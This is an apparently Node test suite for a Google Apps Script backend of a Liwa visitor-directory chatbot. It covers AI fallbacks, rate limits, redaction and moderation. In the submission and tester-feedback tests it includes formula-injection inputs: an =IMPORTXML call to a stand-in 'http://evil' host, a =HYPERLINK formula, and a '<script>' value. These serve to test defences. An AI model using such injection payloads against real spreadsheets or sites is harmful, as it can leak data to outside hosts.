/* Backend tests. Run: node --test tests/ */
"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const { createEnv, geminiReply } = require("./apps-script-mock");

function ready(opts) {
  const env = createEnv(opts);
  env.ctx.setup();
  return env;
}
const SID = "test-visitor-0001";

test("setup creates every sheet, seeds data once, and is safe to re-run", () => {
  const env = createEnv();
  const msg = env.ctx.setup();
  assert.match(msg, /Setup complete/);
  for (const n of ["Directory", "Events", "Questions", "Clicks", "Submissions", "Reviews", "Tester feedback", "Settings"]) assert.ok(env.sheet(n), n + " exists");
  assert.equal(env.ss.getSpreadsheetTimeZone(), "Asia/Dubai");
  const dir = env.table("Directory");
  assert.equal(dir.length, 35);
  assert.equal(env.table("Events").length, 21);
  const hotel = dir.find((r) => r.id === "L01");
  assert.equal(hotel.phone, "+971 2 894 8000", "phone kept as text");
  assert.equal(hotel.active, true);
  assert.equal(dir.find((r) => r.id === "G03").active, false);
  assert.ok(env.props.SHEET_ID && env.props.SALT);
  env.ctx.setup();
  assert.equal(env.table("Directory").length, 35, "no duplicate seeding");
  assert.equal(env.table("Settings").length, 12, "no duplicate settings");
});

test("health and bootstrap", () => {
  const env = ready();
  const h = env.get({});
  assert.equal(h.ok, true);
  assert.equal(h.places, 34);
  assert.equal(h.ai, false);
  const b = env.get({ action: "bootstrap" });
  assert.equal(b.ok, true);
  assert.equal(b.directory.length, 34);
  const d1 = b.directory.find((x) => x.id === "D01");
  assert.equal(d1.tel, "+971545061225");
  assert.equal(d1.phone, "+971 54 506 1225");
  assert.match(d1.maps, /^https:\/\/www\.google\.com\/maps\/search\/\?api=1&query=/);
  assert.equal(b.directory.find((x) => x.id === "H00").tel, "999");
  assert.equal(b.directory.find((x) => x.id === "F06").tel, "600522252");
  assert.ok(b.events.length > 5, "upcoming events");
  assert.ok(b.board && Array.isArray(b.board.items));
  assert.ok(b.stats && b.stats.places === 34);
});

test("chat without an AI key uses keyword search and logs anonymously", () => {
  const env = ready();
  const r = env.post({ action: "chat", question: "Where can I buy fresh dates? my number is 050 123 4567", sid: SID, lang: "en" });
  assert.equal(r.ok, true);
  assert.equal(r.source, "search");
  assert.deepEqual(r.businesses.map((b) => b.id), ["D01", "D02"]);
  assert.match(r.qid, /^q/);
  const q = env.table("Questions")[0];
  assert.equal(q.qid, r.qid);
  assert.match(q.question, /\[number\]/, "phone number redacted from the log");
  assert.doesNotMatch(q.question, /123 4567/);
  assert.match(q.visitor, /^v[0-9a-f]{12}$/, "visitor id is a salted hash");
  assert.notEqual(q.visitor, SID);
  const legacy = env.post({ question: "fuel" });
  assert.equal(legacy.ok, true, "old frontend body {question} still works");
  assert.deepEqual(legacy.businesses.map((b) => b.id), ["U01", "U02"]);
});

test("Arabic questions get Arabic answers", () => {
  const env = ready();
  const r = env.post({ action: "chat", question: "وين أقرب محطة بنزين؟", sid: SID });
  assert.equal(r.lang, "ar");
  assert.match(r.answer, /[؀-ۿ]/);
  assert.deepEqual(r.businesses.map((b) => b.id), ["U01", "U02"]);
});

test("unmet needs are logged for the Opportunity Board", () => {
  const env = ready();
  env.post({ action: "chat", question: "where can I get a car wash", sid: SID });
  env.post({ action: "chat", question: "car wash please", sid: "other-visitor-02" });
  env.post({ action: "chat", question: "pharmacy", sid: SID });
  const rows = env.table("Questions");
  assert.equal(rows.filter((r) => r.unmet === true).length, 3);
  env.ctx.refreshData();
  const board = env.get({ action: "board" }).board;
  assert.deepEqual(board.items.map((i) => i.en), ["Car wash"], "min count 2 hides one-offs");
  assert.equal(board.items[0].count, 2);
  assert.equal(board.total_unmet, 3);
});

test("board respects hidden labels and blocks bad words", () => {
  const env = ready();
  const add = (en, n) => { for (let i = 0; i < n; i++) env.ctx.alAppend_("Questions", { timestamp: new Date(), qid: "qx" + en + i, visitor: "v1", unmet: true, need_en: en, need_ar: "" }); };
  add("Camping gear rental", 4); add("Beer", 3); add("Spam thing", 3); add("Late-night food", 2);
  const settings = env.sheet("Settings");
  const rows = env.table("Settings");
  const idx = rows.findIndex((r) => r.key === "board_hidden_needs");
  settings.getRange(idx + 2, 2).setValue("spam thing");
  env.ctx.refreshData();
  const items = env.get({ action: "board" }).board.items.map((i) => i.en);
  assert.deepEqual(items, ["Camping gear rental", "Late-night food"]);
});

test("Gemini answer is used, validated and cleaned", () => {
  const env = ready();
  env.props.GEMINI_API_KEY = "AIzaTESTKEY_1234567890abcdef";
  env.fetchHandler = () => geminiReply({ reply: "**Try Liwa Dates**, call +971 54 506 1225 or see https://x.y 🌴", ids: ["d01", "D02", "FAKE99", "D01"], unmet: false, need_en: "", need_ar: "" });
  const r = env.post({ action: "chat", question: "dates?", sid: SID, history: [{ role: "user", text: "hi" }, { role: "bot", text: "Marhaba!" }] });
  assert.equal(r.source, "ai");
  assert.deepEqual(r.businesses.map((b) => b.id), ["D01", "D02"], "unknown ids dropped, duplicates removed, case fixed");
  assert.doesNotMatch(r.answer, /\*\*|506 1225|https?:/, "markdown, phone numbers and links removed");
  assert.match(r.answer, /Try Liwa Dates/);
  const call = env.fetches[0];
  assert.match(call.url, /models\/gemini-3\.5-flash-lite:generateContent$/);
  assert.equal(call.opts.headers["x-goog-api-key"], "AIzaTESTKEY_1234567890abcdef");
  assert.doesNotMatch(call.url, /key=/, "key not in URL");
  assert.equal(call.body.generationConfig.responseMimeType, "application/json");
  assert.match(call.body.systemInstruction.parts[0].text, /Ask Liwa/);
  const user = call.body.contents[0].parts[0].text;
  assert.match(user, /<directory>[\s\S]*L01 \| Liwa Hotel \/ فندق ليوا \| Stay/);
  assert.match(user, /<events>[\s\S]*Liwa International Festival/);
  assert.match(user, /<conversation_so_far>\nVisitor: hi\nAsk Liwa: Marhaba!/);
  assert.match(user, /REPLY LANGUAGE: English/);
  assert.equal(env.table("Questions")[0].model, "gemini-3.5-flash-lite");
});

test("model chain: 429 on the first model falls through to the next and is remembered", () => {
  const env = ready();
  env.props.GEMINI_API_KEY = "AIzaTESTKEY_1234567890abcdef";
  env.fetchHandler = (url) => url.includes("3.5-flash-lite") ? { code: 429, body: { error: { message: "quota" } } } : geminiReply({ reply: "ok from second", ids: ["U01"], unmet: false });
  const r1 = env.post({ action: "chat", question: "fuel", sid: SID });
  assert.equal(r1.source, "ai");
  assert.match(r1.answer, /second/);
  assert.equal(env.fetches.length, 2);
  env.post({ action: "chat", question: "fuel again", sid: SID });
  assert.equal(env.fetches.length, 3, "the 429 model is skipped while cooling down");
  assert.ok(!env.fetches[2].url.includes("3.5-flash-lite"));
});

test("if every model fails the visitor still gets a keyword answer", () => {
  for (const bad of [
    { code: 500, body: "Internal error" },
    { code: 200, body: "not json at all" },
    geminiReply("Sure! here you go"),
    { code: 200, body: { promptFeedback: { blockReason: "SAFETY" } } },
    { code: 200, body: { candidates: [{ finishReason: "MAX_TOKENS", content: { parts: [] } }] } },
    geminiReply({ reply: "", ids: [] })
  ]) {
    const env = ready();
    env.props.GEMINI_API_KEY = "AIzaTESTKEY_1234567890abcdef";
    env.fetchHandler = () => bad;
    const r = env.post({ action: "chat", question: "Where can I buy dates?", sid: SID });
    assert.equal(r.ok, true);
    assert.equal(r.source, "search", JSON.stringify(bad).slice(0, 60));
    assert.deepEqual(r.businesses.map((b) => b.id), ["D01", "D02"]);
    assert.match(env.table("Questions")[0].source, /ai error/);
  }
});

test("JSON wrapped in code fences is accepted", () => {
  const env = ready();
  env.props.GEMINI_API_KEY = "AIzaTESTKEY_1234567890abcdef";
  env.fetchHandler = () => geminiReply("```json\n{\"reply\":\"Fenced\",\"ids\":[\"S01\"],\"unmet\":true,\"need_en\":\"Sandboarding rental\",\"need_ar\":\"تأجير ألواح التزلج\"}\n```");
  const r = env.post({ action: "chat", question: "sandboard?", sid: SID });
  assert.equal(r.source, "ai");
  assert.equal(r.unmet, true);
  const q = env.table("Questions")[0];
  assert.equal(q.need_en, "Sandboarding rental");
  assert.equal(q.need_ar, "تأجير ألواح التزلج");
});

test("site-wide AI budget falls back to search instead of failing", () => {
  const env = ready();
  env.props.GEMINI_API_KEY = "AIzaTESTKEY_1234567890abcdef";
  const rows = env.table("Settings");
  env.sheet("Settings").getRange(rows.findIndex((r) => r.key === "ai_max_per_minute") + 2, 2).setValue("1");
  env.ctx.refreshData();
  env.fetchHandler = () => geminiReply({ reply: "AI", ids: [], unmet: false });
  assert.equal(env.post({ action: "chat", question: "dates", sid: SID }).source, "ai");
  assert.equal(env.post({ action: "chat", question: "dates", sid: SID }).source, "search");
});

test("per-visitor rate limit", () => {
  const env = ready();
  let last;
  for (let i = 0; i < 26; i++) last = env.post({ action: "chat", question: "dates " + i, sid: SID });
  assert.equal(last.source, "limit");
  assert.equal(env.post({ action: "chat", question: "dates", sid: "someone-else-1" }).source, "search");
});

test("feedback marks the question helpful", () => {
  const env = ready();
  const r = env.post({ action: "chat", question: "hotel", sid: SID });
  assert.deepEqual(env.post({ action: "feedback", qid: r.qid, helpful: true, sid: SID }), { ok: true });
  assert.equal(env.table("Questions")[0].helpful, "yes");
  assert.equal(env.post({ action: "feedback", qid: "nope", helpful: true }).ok, false);
  env.ctx.refreshData();
  assert.equal(env.get({ action: "stats" }).stats.helpful_pct, 100);
});

test("clicks are counted per place and action", () => {
  const env = ready();
  assert.deepEqual(env.post({ action: "click", id: "D01", type: "whatsapp", sid: SID }), { ok: true });
  assert.deepEqual(env.get({ event: "click", id: "L01", type: "call", sid: SID }), { ok: true }, "GET click (old frontend)");
  assert.equal(env.post({ action: "click", id: "D01", type: "hack" }).ok, false);
  assert.equal(env.post({ action: "click", id: "ZZZ", type: "call" }).ok, false);
  const c = env.table("Clicks");
  assert.deepEqual(c.map((x) => [x.business_id, x.action]), [["D01", "whatsapp"], ["L01", "call"]]);
  env.ctx.refreshData();
  const s = env.get({ action: "stats" }).stats;
  assert.equal(s.clicks, 2);
  assert.equal(s.local_clicks, 2);
});

test("tester feedback: saved as plain text, checked, private details redacted, works on an older sheet", () => {
  const env = ready();
  assert.equal(env.post({ action: "tester", name: "A", relation: "camper", sid: SID, elapsed: 9000 }).error, "name_required");
  assert.equal(env.post({ action: "tester", name: "Amna", relation: "", sid: SID, elapsed: 9000 }).error, "relation_required");
  const ok = env.post({ action: "tester", name: "=HYPERLINK(\"x\")", role: "camper", relation: "I camp at Moreeb every winter, call me on 0501234567", tried: ["ask", "board", "nope"],
    ease: 5, would_use: "yes", good: "Fast answers", change: "More cafés", publish_ok: true, lang: "ar", from: "poster-F02", sid: SID, elapsed: 9000 });
  assert.equal(ok.ok, true);
  assert.match(ok.id, /^t\d{10}[a-z0-9]+$/);
  const row = env.table("Tester feedback")[0];
  assert.equal(row.name, "=HYPERLINK(\"x\")", "stored as plain text, not a formula");
  assert.equal(row.tried, "ask, board", "unknown choices are dropped");
  assert.match(row.relation, /\[number\]/, "phone numbers typed into feedback are redacted");
  assert.equal(String(row.ease), "5");
  assert.equal(row.publish_ok, "yes");
  assert.equal(row.from, "poster-F02");
  assert.equal(env.post({ action: "tester", name: "Bot", relation: "spam", hp: "x", sid: SID }).id, "t-ok");
  assert.equal(env.post({ action: "tester", name: "Fast bot", relation: "spam", sid: SID, elapsed: 400 }).id, "t-ok");
  assert.equal(env.table("Tester feedback").length, 1, "spam traps drop bots silently");
  env.ss.deleteSheet(env.sheet("Tester feedback"));             // a Sheet set up before this feature existed
  assert.equal(env.post({ action: "tester", name: "Hamad", role: "business", relation: "I sell dates in Liwa", sid: SID, elapsed: 9000 }).ok, true);
  assert.equal(env.table("Tester feedback")[0].name, "Hamad");
});

test("submissions: validation, spam traps and formula-injection safety", () => {
  const env = ready();
  const ok = env.post({ action: "submit", kind: "new_place", name: "=IMPORTXML(\"http://evil\",\"//a\")", description: "Fresh rutab from our farm", type: "Dates & farms", area: "Mezaira'a", phone: "0501234567", sid: SID, elapsed: 9000 });
  assert.equal(ok.ok, true);
  const row = env.table("Submissions")[0];
  assert.equal(row.status, "pending");
  assert.equal(row.name, "=IMPORTXML(\"http://evil\",\"//a\")", "stored as plain text, not a formula");
  assert.equal(row.phone, "0501234567", "leading zero kept");
  assert.equal(env.post({ action: "submit", kind: "new_place", name: "", description: "x", sid: SID, elapsed: 9000 }).error, "name_required");
  assert.equal(env.post({ action: "submit", kind: "review", business_id: "D01", rating: 9, review: "great", sid: SID, elapsed: 9000 }).error, "rating_required");
  assert.equal(env.post({ action: "submit", kind: "review", business_id: "NOPE", rating: 5, review: "great", sid: SID, elapsed: 9000 }).error, "unknown_place");
  assert.equal(env.post({ action: "submit", kind: "nonsense", sid: SID }).error, "bad_kind");
  const before = env.table("Submissions").length;
  assert.equal(env.post({ action: "submit", kind: "new_place", name: "Bot", description: "spam spam", hp: "http://spam", sid: SID }).ok, true, "honeypot pretends success");
  assert.equal(env.post({ action: "submit", kind: "new_place", name: "Fast", description: "too fast", elapsed: 300, sid: SID }).ok, true, "too-fast pretends success");
  assert.equal(env.table("Submissions").length, before, "spam not stored");
  const flagged = env.post({ action: "submit", kind: "new_place", name: "Liwa Hotel", description: "visit www.spam.com", sid: "another-visitor", elapsed: 9000 });
  assert.equal(flagged.ok, true);
  assert.match(env.table("Submissions").at(-1).flags, /contains link.*possible duplicate of L01/);
});

test("moderation: approving publishes places, reviews and corrections", () => {
  const env = ready();
  env.post({ action: "submit", kind: "new_place", name: "Umm Ali Firewood", description: "Firewood and charcoal, delivers to camps at Moreeb", type: "Camping supplies", area: "Tal Moreeb", phone: "+971 50 111 2222", is_owner: true, sid: SID, elapsed: 9000 });
  env.post({ action: "submit", kind: "review", business_id: "D01", rating: 5, review: "Best khalas in Liwa", sid: SID, elapsed: 9000 });
  env.post({ action: "submit", kind: "review", business_id: "D01", rating: 4, review: "Nice gift boxes", sid: "visitor-two-22", elapsed: 9000 });
  env.post({ action: "submit", kind: "correction", business_id: "F03", description: "New number", phone: "0509998888", sid: SID, elapsed: 9000 });
  env.post({ action: "submit", kind: "correction", business_id: "F05", description: "Closed down", closed: true, sid: SID, elapsed: 9000 });
  const subs = env.sheet("Submissions");
  const head = subs.rows()[0];
  const statusCol = head.indexOf("status") + 1;
  for (let r = 2; r <= 6; r++) subs.getRange(r, statusCol).setValue("approved");
  const msg = env.ctx.publishApproved();
  assert.match(msg, /1 new place\(s\), 2 correction\(s\), 2 review\(s\)/);
  const dir = env.table("Directory");
  const added = dir.find((r) => r.id === "C001");
  assert.equal(added.name, "Umm Ali Firewood");
  assert.equal(added.verification, "owner_confirmed");
  assert.equal(added.phone, "+971 50 111 2222");
  assert.equal(dir.find((r) => r.id === "F03").phone, "0509998888");
  assert.equal(dir.find((r) => r.id === "F05").active, false);
  assert.ok(env.table("Submissions").every((r) => r.status === "published" && r.processed_at));
  const b = env.get({ action: "bootstrap" });
  const d1 = b.directory.find((x) => x.id === "D01");
  assert.equal(d1.rating.count, 2);
  assert.equal(d1.rating.avg, 4.5);
  assert.equal(d1.rating.tips[0].text, "Nice gift boxes", "newest tip first");
  assert.ok(!b.directory.find((x) => x.id === "F05"), "closed place hidden");
  assert.equal(b.directory.find((x) => x.id === "F03").tel, "+971509998888");
  const r = env.post({ action: "chat", question: "firewood near moreeb", sid: SID });
  assert.equal(r.businesses[0].id, "C001", "new place is found by search right away");
  assert.match(env.ctx.publishApproved(), /Nothing to publish/);
});

test("onEdit auto-publishes when a moderator picks 'approved'", () => {
  const env = ready();
  env.post({ action: "submit", kind: "review", business_id: "L01", rating: 5, review: "Lovely pool", sid: SID, elapsed: 9000 });
  const subs = env.sheet("Submissions");
  const col = subs.rows()[0].indexOf("status") + 1;
  const range = subs.getRange(2, col);
  range.setValue("approved");
  env.ctx.onEdit({ range, source: env.ss });
  assert.equal(env.table("Submissions")[0].status, "published");
  assert.equal(env.table("Reviews").length, 1);
  env.ctx.onEdit({ range: env.sheet("Directory").getRange(2, 1), source: env.ss });
  env.ctx.onEdit(undefined);
});

test("menu actions: checkSetup, setApiKey, testQuestion, buildReport", () => {
  const env = ready({ webAppUrl: "https://script.google.com/macros/s/abc/exec" });
  let msg = env.ctx.checkSetup();
  assert.doesNotMatch(msg, /❌/);
  assert.match(msg, /34 active places/);
  assert.match(msg, /No AI key yet/);
  assert.match(msg, /Web app URL: https:\/\/script\.google\.com/);
  env.setUiMode("menu");
  env.prompts.push("short");
  env.ctx.setApiKey();
  assert.equal(env.props.GEMINI_API_KEY, undefined, "invalid key rejected");
  env.prompts.push("AIzaSyD-REALISH_key_1234567890abcd");
  env.ctx.setApiKey();
  assert.equal(env.props.GEMINI_API_KEY, "AIzaSyD-REALISH_key_1234567890abcd");
  env.fetchHandler = (url) => url.includes("3.8-flash") ? { code: 404, body: "model not found" } : geminiReply({ reply: "ok", ids: [], unmet: false });
  msg = env.ctx.checkSetup();
  assert.match(msg, /AI model gemini-3\.5-flash-lite works/);
  assert.match(msg, /gemini-3\.8-flash failed: HTTP 404 \(model name not found/);
  assert.match(msg, /AI ready/);
  env.prompts.push("where are the forts?");
  env.fetchHandler = () => geminiReply({ reply: "Try Al Meel Fort!", ids: ["S04"], unmet: false });
  env.ctx.testQuestion();
  assert.match(env.alerts.at(-1), /Try Al Meel Fort!/);
  env.post({ action: "click", id: "S04", type: "directions", sid: SID });
  env.ctx.buildReport();
  const report = env.sheet("Report").rows().map((r) => r.join(" | ")).join("\n");
  assert.match(report, /Questions asked \| 1/);
  assert.match(report, /S04 \| Al Meel Fort \| 0 \| 0 \| 1 \| 0/);
});

test("poster/QR source is tracked", () => {
  const env = ready();
  env.post({ action: "chat", question: "karak", sid: SID, from: "poster-F02" });
  env.post({ action: "click", id: "F02", type: "directions", sid: SID, from: "poster-F02" });
  env.post({ action: "chat", question: "karak", sid: SID, from: "<script>" });
  assert.equal(env.table("Questions")[0].from, "poster-F02");
  assert.equal(env.table("Clicks")[0].from, "poster-F02");
  assert.equal(env.table("Questions")[1].from, "", "unsafe value dropped");
  env.ctx.buildReport();
  assert.match(env.sheet("Report").rows().map((r) => r.join(" | ")).join("\n"), /poster-F02 \| 1 \| 1/);
});

test("bad requests never crash", () => {
  const env = ready();
  assert.deepEqual(env.post("{not json"), { ok: false, error: "bad_json" });
  assert.equal(env.post({ action: "chat", question: "   " }).error, "empty_question");
  assert.equal(env.post({ action: "what" }).error, "unknown_action");
  const broken = createEnv();
  const r = broken.get({ action: "bootstrap" });
  assert.equal(r.ok, false);
  assert.match(r.error, /Set up sheets/);
});

test("large directories are cached in chunks and trimmed for the AI", () => {
  const env = ready();
  const sh = env.sheet("Directory");
  const head = sh.rows()[0];
  for (let i = 0; i < 260; i++) {
    const row = head.map((h) => ({ id: "X" + i, active: true, name: "Test Place " + i, type: "Food & cafés", area: "Mezaira'a",
      description: "A long description ".repeat(20), keywords: "test, food, cafe, اكل", verification: "public_listing" }[h] || ""));
    sh.appendRow(row);
  }
  env.ctx.refreshData();
  const b1 = env.get({ action: "bootstrap" });
  assert.equal(b1.directory.length, 294);
  assert.ok(env.cache.get("snap_v1:n") && Number(env.cache.get("snap_v1:n").v) > 1, "stored in several chunks");
  const b2 = env.get({ action: "bootstrap" });
  assert.equal(b2.directory.length, 294, "read back from cache");
  env.props.GEMINI_API_KEY = "AIzaTESTKEY_1234567890abcdef";
  env.fetchHandler = () => geminiReply({ reply: "ok", ids: ["H00"], unmet: false });
  env.post({ action: "chat", question: "test cafe", sid: SID });
  const ctxText = env.fetches[0].body.contents[0].parts[0].text;
  const lines = ctxText.split("<directory>\n")[1].split("\n</directory>")[0].split("\n");
  assert.ok(lines.length <= 80, "directory trimmed to " + lines.length);
  assert.ok(lines.some((l) => l.startsWith("H00 |")), "emergency card always included");
});

test("location is used for distances but never stored", () => {
  const env = ready();
  const r = env.post({ action: "chat", question: "coffee", sid: SID, loc: { lat: 23.14, lng: 53.79 } });
  assert.ok(r.businesses.every((b) => b.km === null || typeof b.km === "number"));
  const q = env.table("Questions")[0];
  assert.equal(q.used_location, "yes");
  assert.ok(!JSON.stringify(q).includes("23.14"), "coordinates not logged");
});

test("OpenAI-compatible provider works and retries without JSON mode", () => {
  const env = ready();
  Object.assign(env.props, { AI_PROVIDER: "openai", OPENAI_API_KEY: "sk-test-123456789012345678901", OPENAI_BASE_URL: "https://api.groq.com/openai/v1/" });
  const rows = env.table("Settings");
  env.sheet("Settings").getRange(rows.findIndex((r) => r.key === "ai_models") + 2, 2).setValue("llama-test");
  env.ctx.refreshData();
  env.fetchHandler = (url, o, n) => {
    const body = JSON.parse(o.payload);
    if (body.response_format) return { code: 400, body: "json mode unsupported" };
    return { code: 200, body: { choices: [{ message: { content: JSON.stringify({ reply: "Groq says hi", ids: ["L01"], unmet: false }) } }] } };
  };
  const r = env.post({ action: "chat", question: "hotel", sid: SID });
  assert.equal(r.source, "ai");
  assert.equal(r.answer, "Groq says hi");
  assert.equal(env.fetches[0].url, "https://api.groq.com/openai/v1/chat/completions");
  assert.equal(env.fetches[0].opts.headers.Authorization, "Bearer sk-test-123456789012345678901");
});

test("reply cleaner keeps emergency numbers and dates", () => {
  const env = ready();
  const c = env.ctx.alCleanReply_("Call 999 or 998 now. Event on 2026-12-19. Hotel: +971 2 894 8000. ## Title\n- item");
  assert.match(c, /999/);
  assert.match(c, /998/);
  assert.match(c, /2026-12-19/);
  assert.doesNotMatch(c, /894 8000/);
  assert.doesNotMatch(c, /##/);
});

test("works when openById is not allowed (simple triggers)", () => {
  const env = ready({ openByIdFails: true });
  assert.equal(env.get({}).ok, true);
});
